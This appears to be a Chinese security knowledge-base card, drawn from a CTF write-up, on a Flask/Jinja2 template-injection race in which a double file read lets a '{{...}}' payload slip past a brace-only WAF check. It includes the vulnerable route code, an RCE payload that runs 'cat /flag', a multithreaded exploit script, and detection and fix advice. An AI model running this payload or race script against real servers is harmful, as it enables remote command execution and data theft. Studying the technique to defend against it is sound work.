---
id: web-python-ssti-double-read-race-send-read-waf-bypass
title: Flask 模板注入双读竞态：并发 send/read 让首次读取旧内容通过「不含 {」WAF、二次读取命中恶意模板
type: scenario
domain: web
path: web/python/ssti
technique: flask-ssti-double-read-toctou-race-waf-bypass
tags:
- python
- flask
- ssti
- jinja2
- race-condition
- toctou
- waf-bypass
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1084
  verified_at: '2026-12-12T18:07:34+08:00'
  notes: 已对照原文与图04 app.py源码核对：read路由两次readmsg（校验一次、渲染一次）、只查{的WAF、render_template_string、send写同一message.txt均一致；原文exp已改为target占位不含比赛名；原文仅给出多线程exp未附回显截图，卡中已注明
url: /docs/web/python/ssti/web-python-ssti-double-read-race-send-read-waf-bypass/
draft: false
kb_aliases:
- SSTI 竞态绕过
- 双读 TOCTOU
- readmsg 两次读取
- render_template_string 竞争
- 不含花括号 WAF 绕过
---

# 一句话结论

应用把用户消息写入文件，`/read` 里先用 `if "{" not in readmsg()` 做“禁止花括号”的 WAF 检查，再用**第二次** `readmsg()` 的结果去 `render_template_string`；由于校验与使用是两次独立的文件读取且没有锁，攻击者并发调用 `/send` 写入 Jinja 模板载荷、同时高频请求 `/read`，即可让某次请求的第一次读取读到旧的无害内容（通过检查）、第二次读取读到刚写入的 `{{...}}` 载荷，最终进入模板渲染执行任意表达式（SSTI）。

# 原理

- **双读结构**：原文代码为
  `if "{" not in readmsg(): show = show_msg.replace("{{message}}", readmsg()); return render_template_string(show)`。
  `readmsg()` 被调用两次：第一次只用于校验，第二次才把内容放进模板。两次读取之间没有任何原子性保证。
- **TOCTOU**：`/send` 以 `open(filename, 'w')` 覆盖写同一文件；攻击者在第一次读取返回旧内容之后、第二次读取之前把文件替换为 `{{...}}` 载荷，检查针对的是旧值，渲染使用的是新值——检查对象与使用对象不是同一份数据。
- **渲染放大**：`show_msg` 本身是包含 `{{message}}` 的 Jinja 模板，`replace` 后整串进入 `render_template_string`；注入的 `{{g.pop.__globals__.__builtins__.__import__('os').popen('cat /flag').read()}}` 在渲染时执行命令并把输出拼进响应。
- **为什么高并发有效**：单次尝试的竞态窗口只有两次文件读取之间的微秒级间隙，成功概率低；但每次 `/read` 都重新竞争，配合多个 `/send` 线程持续覆盖文件，多次请求内必有一次命中（原文用 10 个 send + 10 个 read 线程循环）。
- **成立前提**：检查只针对部分危险字符（只查 `{`，未查 `%`/`#` 等 Jinja 语法）且不阻断后续渲染；文件内容在检查和使用之间可变；应用无文件锁/无内容快照。

# 触发条件

- 存在“先检查后使用”的模板渲染路由，检查与使用分别读取同一可变来源（文件、数据库、缓存）。
- 检查内容与渲染内容之间存在可被攻击者并发修改的窗口（无锁、无事务、无快照）。
- WAF 黑名单不完整（本例只禁 `{`），且渲染函数为 `render_template_string`/`Template(...).render` 等动态模板。
- 攻击者可并发发送写请求与读请求，或能控制两次读取之间的数据源。

# 利用步骤

1. 审阅读取逻辑，确认同一数据源被读取两次（一次校验、一次使用），且两次之间无锁。
2. 准备 Jinja 载荷，例如 `{{g.pop.__globals__.__builtins__.__import__('os').popen('cat /flag').read()}}`。
3. 启动多个线程持续 POST `/send` 写入该载荷；同时启动多个线程高频 GET `/read`。
4. 在 `waf!!` 与正常响应中筛选包含命令输出的响应；命中即表示某次请求第一次读到旧内容、第二次读到载荷。
5. 根据回显调整载荷（读文件、执行命令、反弹 shell）。

# PoC

原文核心逻辑（简化）：

```python
def read_message():
    if "{" not in readmsg():          # 第一次读取：仅做校验
        show = show_msg.replace("{{message}}", readmsg())  # 第二次读取：实际使用
        return render_template_string(show)
    return 'waf!!'
```

并发利用（原文思路）：

```python
import requests, threading

def send_payload():
    payload = "{{g.pop.__globals__.__builtins__.__import__('os').popen('cat /flag').read()}}"
    requests.post("http://target/app/send", data={"message": payload})

def read_message():
    print(requests.get("http://target/app/read").text)

while True:
    t1 = threading.Thread(target=send_payload)
    t2 = threading.Thread(target=read_message)
    t1.start(); t2.start(); t1.join(); t2.join()
```

说明：原文用多线程 send/read 竞争，预期在响应中获得命令回显；原文未附回显截图，本卡未复跑。

# 变体与关联

- 双读可换成“检查字符串、执行时重新取值”的任何形式：检查 `os.path.exists` 后再 `open`（符号链接/替换文件）、检查 SQL 后再次查询、检查缓存后回源。
- 不完整黑名单可独立利用：只禁 `{` 时可用 `{%...%}`、`{{...}}` 的其他编码/截断；但本卡的要点是用竞态让检查根本不看到危险字符。
- 关联：[[web-python-ssti-bottle-brace-dot-banned-getattr-noecho-exfil]]（花括号被禁时的其他绕过思路）、[[web-generic-file-inclusion-template-substring-check-dotdot-read-write]]（检查与使用不一致的同类模式）。
- 边界：检查与渲染使用同一份内存快照、文件加锁、或渲染前对内容再次过滤时，竞态无效；高并发下也可能多次命中 `waf!!` 属正常。

# 检测与防御

- 检测：同一路由短时间内大量 `/send` 与 `/read` 并发；响应中出现命令输出/模板表达式结果；消息文件被高频覆盖；WAF 拦截日志与渲染日志的请求体不一致（检查时与渲染时内容不同）。
- 防御：一次读取、检查、渲染同一变量，禁止二次读取（`msg = readmsg(); if "{" not in msg: render(msg)`）；对消息文件加锁/使用事务；改用静态模板 + 转义变量而非 `render_template_string`；对模板语法做白名单校验（拒绝 `{`、`%`、`#` 等组合）并禁用 Jinja 危险全局。
